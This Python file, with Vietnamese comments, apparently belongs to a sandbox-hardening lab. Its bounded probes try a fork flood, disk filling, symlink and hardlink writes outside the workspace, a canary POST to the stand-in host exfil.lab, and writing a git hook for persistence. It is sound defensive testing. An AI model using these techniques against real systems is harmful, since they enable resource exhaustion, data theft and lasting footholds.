"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError:                                      # EAGAIN: Resource temporarily unavailable
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError:
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError:
        return "blocked"


# --- Probe thứ 6 (assignment Bài 3.2) --------------------------------------
# Chủ đề: cài cắm để TỒN TẠI LÂU DÀI bằng cách ghi một git hook vào .git/hooks.
# Một hook ghi được = kẻ tấn công chạy code mỗi lần có thao tác git → persistence.
# Lớp phòng thủ: srt mandatory-deny ghi vào .git/hooks (EACCES/EROFS); container
# read-only root + mount :ro (EROFS); cap-drop không liên quan ở đây.
GIT_HOOKS = os.environ.get("D24_GIT_HOOKS", os.path.join(os.getcwd(), ".git", "hooks"))


def git_hooks_probe(hooks_dir: str | None = None) -> str:
    """Kỳ vọng: write-protection trên .git/hooks từ chối với EACCES/EPERM/EROFS.

    CÓ GIỚI HẠN & an toàn ngoài sandbox: chỉ ghi MỘT file marker nhỏ (không nội dung
    thực thi nguy hiểm), rồi xóa ngay trong finally. Không sửa hook có sẵn.

    Chỉ tính "blocked" khi gặp đúng lỗi của lớp chặn ghi (EACCES/EPERM/EROFS). Lỗi
    khác (vd. ENOENT: không có .git/hooks) KHÔNG phải blocked — trả "error:" để khỏi
    tính blocked giả. Xem disk_probe để hiểu vì sao phải phân biệt errno.
    """
    hooks_dir = hooks_dir or GIT_HOOKS
    if not os.path.isdir(hooks_dir):
        return f"error: không có {hooks_dir} (không thể thử persistence)"
    payload = os.path.join(hooks_dir, "post-checkout.d24probe")   # tên lạ, không phải hook thật
    existed = os.path.exists(payload)
    try:
        with open(payload, "w") as f:
            f.write("#!/bin/sh\n# D24 persistence probe marker — vô hại, sẽ bị xóa\n")
        os.chmod(payload, 0o755)                                  # hook phải +x mới chạy được
        return "LEAKED"                                           # ghi được hook → persistence lọt
    except OSError as e:
        if e.errno in (errno.EACCES, errno.EPERM, errno.EROFS):   # đúng lỗi của write-protection
            return "blocked"
        return f"error: {e}"                                      # lỗi khác → KHÔNG tính blocked
    finally:
        if not existed and os.path.lexists(payload):
            os.remove(payload)
